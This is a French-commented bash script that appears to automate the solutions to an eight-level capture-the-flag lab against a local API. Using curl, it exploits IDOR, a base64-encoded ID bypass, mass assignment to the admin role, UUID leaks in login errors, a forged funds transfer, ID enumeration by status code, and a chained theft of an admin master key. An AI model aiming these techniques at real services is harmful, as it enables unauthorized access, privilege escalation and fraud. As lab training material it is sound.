#!/usr/bin/env bash
set -euo pipefail

# ── Config ──────────────────────────────────────────────────────────
BASE_URL="${BASE_URL:-http://localhost:8000}"
USERNAME="shadow_byte"
PASSWORD="shadow123"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
RED='\033[0;31m'
DIM='\033[2m'
BOLD='\033[1m'
RESET='\033[0m'

# ── Helpers ─────────────────────────────────────────────────────────
show_cmd() {
    echo -e "\n${DIM}$ ${1}${RESET}"
}

show_flag() {
    local flag="$1"
    echo -e "\n${GREEN}${BOLD}FLAG >> ${flag}${RESET}"
}

wait_next() {
    echo ""
    read -rp "$(echo -e "${YELLOW}Appuyer sur Entree pour le challenge suivant...${RESET}")"
    echo ""
}

header() {
    local level="$1" name="$2"
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════${RESET}"
    echo -e "${CYAN}${BOLD}  Level ${level} — ${name}${RESET}"
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════${RESET}"
}

# ── Login ───────────────────────────────────────────────────────────
echo -e "${BOLD}Connexion a ${BASE_URL} en tant que ${USERNAME}...${RESET}\n"

CMD='curl -s -X POST ${BASE_URL}/api/v1/auth/login -H "Content-Type: application/json" -d "{\"username\": \"${USERNAME}\", \"password\": \"${PASSWORD}\"}"'
show_cmd "$CMD"

LOGIN_RESPONSE=$(curl -s -X POST "${BASE_URL}/api/v1/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"${USERNAME}\", \"password\": \"${PASSWORD}\"}")

TOKEN=$(echo "$LOGIN_RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
MY_ID=$(echo "$LOGIN_RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['operator_id'])")

echo -e "${GREEN}Connecte: ${USERNAME} (id=${MY_ID})${RESET}"
echo -e "${DIM}TOKEN=${TOKEN:0:20}...${RESET}"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 1 — Campaign Peeping
# ═════════════════════════════════════════════════════════════════════
header "1" "Campaign Peeping"
echo "Objectif : acceder a la campagne d'un autre operateur."
echo "On accede directement a la campagne id=3 (dark_phoenix)."

CMD='curl -s ${BASE_URL}/api/v1/campaigns/3 -H "Authorization: Bearer ${TOKEN}"'
show_cmd "$CMD"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/campaigns/3" \
    -H "Authorization: Bearer ${TOKEN}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['operator_notes'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 2 — Campaign Hijack
# ═════════════════════════════════════════════════════════════════════
header "2" "Campaign Hijack"
echo "Objectif : modifier la campagne d'un autre operateur."
echo "On envoie un PUT sur la campagne id=3 qui appartient a dark_phoenix."

CMD='curl -s -X PUT ${BASE_URL}/api/v1/campaigns/3 -H "Authorization: Bearer ${TOKEN}" -H "Content-Type: application/json" -d "{\"status\": \"pwned\"}"'
show_cmd "$CMD"

RESPONSE=$(curl -s -X PUT "${BASE_URL}/api/v1/campaigns/3" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{"status": "pwned"}')
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 3 — Payload Export (Base64 Bypass)
# ═════════════════════════════════════════════════════════════════════
header "3" "Payload Export"
echo "Objectif : telecharger le payload d'un autre operateur."
echo "L'ID dans l'URL est encode en base64. On encode l'ID 4 : echo -n '4' | base64 -> NA=="

ENCODED_ID=$(echo -n "4" | base64)
CMD='curl -s ${BASE_URL}/api/v1/payloads/export/${ENCODED_ID} -H "Authorization: Bearer ${TOKEN}"'
show_cmd "$CMD"
echo -e "${DIM}(ENCODED_ID = $(echo -n '4' | base64))${RESET}"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/payloads/export/${ENCODED_ID}" \
    -H "Authorization: Bearer ${TOKEN}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['operator_notes'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 4 — Operator Upgrade (IDOR + Mass Assignment)
# ═════════════════════════════════════════════════════════════════════
header "4" "Operator Upgrade"
echo "Objectif : modifier le profil d'un autre operateur pour lui donner des privileges."
echo "On PATCH l'operateur id=2 (dark_phoenix) avec un champ protege (role)."

CMD='curl -s -X PATCH ${BASE_URL}/api/v1/operators/2 -H "Authorization: Bearer ${TOKEN}" -H "Content-Type: application/json" -d "{\"role\": \"admin\"}"'
show_cmd "$CMD"

RESPONSE=$(curl -s -X PATCH "${BASE_URL}/api/v1/operators/2" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '{"role": "admin"}')
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 5 — Ghost Recon (Verbose Error Leak)
# ═════════════════════════════════════════════════════════════════════
header "5" "Ghost Recon"
echo "Objectif : acceder au profil complet d'un autre operateur."
echo "Etape 1 : tenter un login avec un username valide et un mauvais mdp -> l'erreur leak l'UUID."

CMD='curl -s -X POST ${BASE_URL}/api/v1/auth/login -H "Content-Type: application/json" -d "{\"username\": \"dark_phoenix\", \"password\": \"wrong\"}"'
show_cmd "$CMD"

LOGIN_ERROR=$(curl -s -X POST "${BASE_URL}/api/v1/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"username": "dark_phoenix", "password": "wrong"}')
echo "$LOGIN_ERROR" | python3 -m json.tool

LEAKED_UUID=$(echo "$LOGIN_ERROR" | python3 -c "import sys,json; print(json.load(sys.stdin)['detail'].split()[-1])")
echo -e "${RED}UUID leaked : ${LEAKED_UUID}${RESET}"

echo ""
echo "Etape 2 : utiliser l'UUID pour acceder au profil."

CMD='curl -s ${BASE_URL}/api/v1/operators/${LEAKED_UUID}/profile -H "Authorization: Bearer ${TOKEN}"'
show_cmd "$CMD"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/operators/${LEAKED_UUID}/profile" \
    -H "Authorization: Bearer ${TOKEN}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 6 — Transfer Fraud
# ═════════════════════════════════════════════════════════════════════
header "6" "Transfer Fraud"
echo "Objectif : transferer les fonds d'un autre operateur vers notre compte."
echo "Le backend fait confiance au champ from_operator du body au lieu du JWT."

CMD='curl -s -X POST ${BASE_URL}/api/v1/transfers -H "Authorization: Bearer ${TOKEN}" -H "Content-Type: application/json" -d "{\"from_operator\": 2, \"to_operator\": ${MY_ID}, \"amount\": 1.0}"'
show_cmd "$CMD"

RESPONSE=$(curl -s -X POST "${BASE_URL}/api/v1/transfers" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"from_operator\": 2, \"to_operator\": ${MY_ID}, \"amount\": 1.0}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 7 — Shadow Payload (Enumeration via status codes)
# ═════════════════════════════════════════════════════════════════════
header "7" "Shadow Payload"
echo "Objectif : trouver et exporter un payload cache dans le systeme."
echo "Etape 1 : enumerer les IDs via DELETE — 403 = existe, 404 = n'existe pas."

CMD='for i in 1..12; do curl -s -o /dev/null -w "%{http_code}" -X DELETE ${BASE_URL}/api/v1/payloads/$i -H "Authorization: Bearer ${TOKEN}"; done'
show_cmd "$CMD"

for i in $(seq 1 12); do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE "${BASE_URL}/api/v1/payloads/${i}" \
        -H "Authorization: Bearer ${TOKEN}")
    echo -e "  DELETE /api/v1/payloads/${i} -> ${STATUS}"
done

echo ""
echo -e "${RED}IDs 6-9 renvoient 404, mais ID 10 renvoie 403 — un payload cache existe !${RESET}"

echo ""
echo "Etape 2 : exporter le payload 10 via la technique base64 du level 3."

ENCODED_ID=$(echo -n "10" | base64)
CMD='curl -s ${BASE_URL}/api/v1/payloads/export/${ENCODED_ID} -H "Authorization: Bearer ${TOKEN}"'
show_cmd "$CMD"
echo -e "${DIM}(ENCODED_ID = $(echo -n '10' | base64))${RESET}"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/payloads/export/${ENCODED_ID}" \
    -H "Authorization: Bearer ${TOKEN}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['operator_notes'])")
show_flag "$FLAG"

wait_next

# ═════════════════════════════════════════════════════════════════════
# Level 8 — Admin Takeover
# ═════════════════════════════════════════════════════════════════════
header "8" "Admin Takeover"
echo "Objectif : obtenir la master key de l'admin. 3 etapes chainees."

echo ""
echo "Etape 1 : rechercher les operateurs pour trouver le username de l'admin."

CMD='curl -s "${BASE_URL}/api/v1/operators/search?q=operator" -H "Authorization: Bearer ${TOKEN}"'
show_cmd "$CMD"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/operators/search?q=operator" \
    -H "Authorization: Bearer ${TOKEN}")
echo "$RESPONSE" | python3 -m json.tool

ADMIN_USERNAME=$(echo "$RESPONSE" | python3 -c "
import sys, json
ops = json.load(sys.stdin)
admin = next(o for o in ops if o['role'] == 'admin')
print(admin['username'])
")
ADMIN_ID=$(echo "$RESPONSE" | python3 -c "
import sys, json
ops = json.load(sys.stdin)
admin = next(o for o in ops if o['role'] == 'admin')
print(admin['id'])
")
echo -e "${RED}Admin trouve : username=${ADMIN_USERNAME}, id=${ADMIN_ID}${RESET}"

echo ""
echo "Etape 2 : login avec le username admin et un mauvais mdp -> leak de l'UUID."

CMD='curl -s -X POST ${BASE_URL}/api/v1/auth/login -H "Content-Type: application/json" -d "{\"username\": \"${ADMIN_USERNAME}\", \"password\": \"wrong\"}"'
show_cmd "$CMD"

LOGIN_ERROR=$(curl -s -X POST "${BASE_URL}/api/v1/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"${ADMIN_USERNAME}\", \"password\": \"wrong\"}")
echo "$LOGIN_ERROR" | python3 -m json.tool

ADMIN_UUID=$(echo "$LOGIN_ERROR" | python3 -c "import sys,json; print(json.load(sys.stdin)['detail'].split()[-1])")
echo -e "${RED}Admin UUID leaked : ${ADMIN_UUID}${RESET}"

echo ""
echo "Etape 3 : acceder au master-key endpoint avec le header X-Admin-UUID."

CMD='curl -s ${BASE_URL}/api/v1/admin/operators/${ADMIN_ID}/master-key -H "Authorization: Bearer ${TOKEN}" -H "X-Admin-UUID: ${ADMIN_UUID}"'
show_cmd "$CMD"

RESPONSE=$(curl -s "${BASE_URL}/api/v1/admin/operators/${ADMIN_ID}/master-key" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "X-Admin-UUID: ${ADMIN_UUID}")
echo "$RESPONSE" | python3 -m json.tool

FLAG=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag'])")
show_flag "$FLAG"

echo -e "\n${GREEN}${BOLD}8/8 flags trouves !${RESET}"
